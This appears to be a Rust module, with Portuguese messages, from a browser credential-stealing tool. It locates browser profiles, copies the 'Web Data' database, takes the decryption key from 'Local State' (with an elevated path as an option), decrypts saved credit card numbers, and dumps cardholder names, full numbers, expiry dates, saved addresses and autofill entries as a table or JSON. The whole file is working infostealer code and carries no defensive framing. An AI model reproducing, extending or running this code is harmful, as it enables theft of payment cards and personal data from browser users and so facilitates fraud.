use std::path::{Path, PathBuf};

use anyhow::{bail, Context, Result};
use rusqlite::{Connection, OpenFlags};
use windows::core::GUID;

use crate::browsers::Profile;
use crate::crypto;

pub struct Card {
    pub brand: &'static str,
    pub name: String,
    pub number: String,
    pub month: i64,
    pub year: i64,
    pub nickname: String,
}

pub struct Address {
    pub fields: Vec<(&'static str, String)>,
}

fn db_path(profile: &Path) -> Option<PathBuf> {
    let p = profile.join("Web Data");
    p.exists().then_some(p)
}

fn copy_db(src: &Path, tmp: &Path) -> Result<PathBuf> {
    let dst = tmp.join("Web Data");
    std::fs::copy(src, &dst).with_context(|| format!("não copiou {}", src.display()))?;

    for ext in ["-wal", "-shm"] {
        let side = src.with_file_name(format!("Web Data{ext}"));
        if side.exists() {
            let _ = std::fs::copy(&side, tmp.join(format!("Web Data{ext}")));
        }
    }
    Ok(dst)
}

fn columns(conn: &Connection, table: &str) -> Vec<String> {
    let mut out = Vec::new();
    if let Ok(mut st) = conn.prepare(&format!("PRAGMA table_info({table})")) {
        if let Ok(rows) = st.query_map([], |r| r.get::<_, String>(1)) {
            out.extend(rows.flatten());
        }
    }
    out
}

fn brand(number: &str) -> &'static str {
    let d: String = number.chars().filter(|c| c.is_ascii_digit()).collect();
    match d.as_bytes() {
        [b'4', ..] => "Visa",
        [b'5', b'1'..=b'5', ..] | [b'2', b'2'..=b'7', ..] => "Mastercard",
        [b'3', b'4' | b'7', ..] => "Amex",
        [b'6', ..] => "Discover",
        [b'3', ..] => "Diners/JCB",
        _ => "?",
    }
}

fn mask(number: &str) -> String {
    let d: String = number.chars().filter(|c| c.is_ascii_digit()).collect();
    if d.len() < 8 {
        return d;
    }
    format!("{} **** {}", &d[..4], &d[d.len() - 4..])
}

fn read_cards(
    conn: &Connection,
    key: &[u8; 32],
    clsid: Option<&GUID>,
    elevated: bool,
    all: bool,
) -> Vec<Card> {
    let mut out = Vec::new();
    let Ok(mut st) = conn.prepare(
        "SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year, nickname, guid
         FROM credit_cards",
    ) else {
        return out;
    };

    let rows = match st.query_map([], |r| {
        Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, Vec<u8>>(1).unwrap_or_default(),
            r.get::<_, i64>(2).unwrap_or(0),
            r.get::<_, i64>(3).unwrap_or(0),
            r.get::<_, String>(4).unwrap_or_default(),
            r.get::<_, String>(5).unwrap_or_default(),
        ))
    }) {
        Ok(r) => r,
        Err(_) => return out,
    };

    for row in rows.flatten() {
        let (name, enc, month, year, nickname, guid) = row;

        let number = if enc.is_empty() {
            String::new()
        } else {
            match crypto::decrypt_card(&enc, key, &guid, clsid, elevated) {
                Ok(n) => n,
                Err(e) => {
                    if all {
                        eprintln!("    cartão {name}: {e}");
                    }
                    continue;
                }
            }
        };

        if number.is_empty() {
            continue;
        }

        out.push(Card {
            brand: brand(&number),
            name,
            number,
            month,
            year,
            nickname,
        });
    }
    out
}

fn read_addresses(conn: &Connection) -> Vec<Address> {
    let mut out = Vec::new();
    let cols = columns(conn, "addresses");

    if !cols.is_empty() {
        let wanted = [
            ("label", "rótulo"),
            ("deprecated_full_name", "nome"),
            ("company_name", "empresa"),
            ("street_address", "endereço"),
            ("dependent_locality", "bairro"),
            ("city", "cidade"),
            ("state", "estado"),
            ("zip_code", "CEP"),
            ("country_code", "país"),
        ];

        let present: Vec<(&str, &str)> = wanted
            .iter()
            .copied()
            .filter(|(c, _)| cols.iter().any(|x| x == c))
            .collect();

        if !present.is_empty() {
            let list: Vec<&str> = present.iter().map(|(c, _)| *c).collect();
            let sql = format!("SELECT {} FROM addresses", list.join(", "));

            if let Ok(mut st) = conn.prepare(&sql) {
                if let Ok(rows) = st.query_map([], |r| {
                    let mut fields = Vec::new();
                    for (i, (_, label)) in present.iter().enumerate() {
                        let v: String = r.get::<_, String>(i).unwrap_or_default();
                        if !v.trim().is_empty() {
                            fields.push((*label, v));
                        }
                    }
                    Ok(fields)
                }) {
                    for f in rows.flatten() {
                        if !f.is_empty() {
                            out.push(Address { fields: f });
                        }
                    }
                }
            }
        }
        return out;
    }

    if let Ok(mut st) = conn.prepare("SELECT name, value FROM autofill") {
        if let Ok(rows) = st.query_map([], |r| {
            Ok((
                r.get::<_, String>(0).unwrap_or_default(),
                r.get::<_, String>(1).unwrap_or_default(),
            ))
        }) {
            for (k, v) in rows.flatten() {
                if !k.trim().is_empty() && !v.trim().is_empty() {
                    out.push(Address {
                        fields: vec![("campo", format!("{k} = {v}"))],
                    });
                }
            }
        }
    }
    out
}

pub fn run(
    user_data: Option<&PathBuf>,
    forced_key: Option<&[u8; 32]>,
    no_elevated: bool,
    all: bool,
    full: bool,
    json: bool,
) -> Result<()> {
    let profiles: Vec<Profile> = match user_data {
        Some(dir) => {
            if !dir.exists() {
                bail!("{} não existe", dir.display());
            }
            crate::browsers::from_user_data(dir.clone())
        }
        None => crate::browsers::discover()?,
    };

    let mut cards: Vec<Card> = Vec::new();
    let mut addresses: Vec<Address> = Vec::new();

    for p in &profiles {
        let Some(src) = db_path(&p.dir) else {
            continue;
        };
        eprintln!("[*] {}", p.browser);

        let key = match forced_key {
            Some(k) => *k,
            None => match crypto::key_from_local_state(&p.user_data.join("Local State")) {
                Ok(k) => k,
                Err(e) => {
                    eprintln!("    chave: {e}");
                    continue;
                }
            },
        };

        let tmp = tempfile::tempdir()?;
        let copied = copy_db(&src, tmp.path())?;

        let conn = Connection::open_with_flags(&copied, OpenFlags::SQLITE_OPEN_READ_ONLY)
            .context("não abriu Web Data")?;

        cards.extend(read_cards(&conn, &key, p.clsid.as_ref(), !no_elevated, all));
        addresses.extend(read_addresses(&conn));
    }

    if cards.is_empty() && addresses.is_empty() {
        eprintln!("[-] nada em Web Data (tente --all)");
        return Ok(());
    }

    if json {
        let c: Vec<_> = cards
            .iter()
            .map(|c| {
                serde_json::json!({
                    "brand": c.brand,
                    "name": c.name,
                    "number": c.number,
                    "month": c.month,
                    "year": c.year,
                    "nickname": c.nickname,
                })
            })
            .collect();
        let a: Vec<_> = addresses
            .iter()
            .map(|a| serde_json::json!(a.fields))
            .collect();
        println!(
            "{}",
            serde_json::to_string_pretty(&serde_json::json!({
                "cards": c,
                "addresses": a,
            }))?
        );
        return Ok(());
    }

    if !cards.is_empty() {
        println!("{:<12} {:<22} {:<22} {:<8} {}", "BANDEIRA", "TITULAR", "NUMERO", "VALIDADE", "APELIDO");
        for c in &cards {
            let num = if full { c.number.clone() } else { mask(&c.number) };
            println!(
                "{:<12} {:<22} {:<22} {:02}/{}   {}",
                c.brand, c.name, num, c.month, c.year, c.nickname
            );
        }
    }

    if !addresses.is_empty() {
        println!();
        for (i, a) in addresses.iter().enumerate() {
            println!("endereço {}", i + 1);
            for (label, value) in &a.fields {
                println!("  {label}: {value}");
            }
        }
    }

    eprintln!("[+] {} cartão(ões), {} endereço(s)", cards.len(), addresses.len());
    Ok(())
}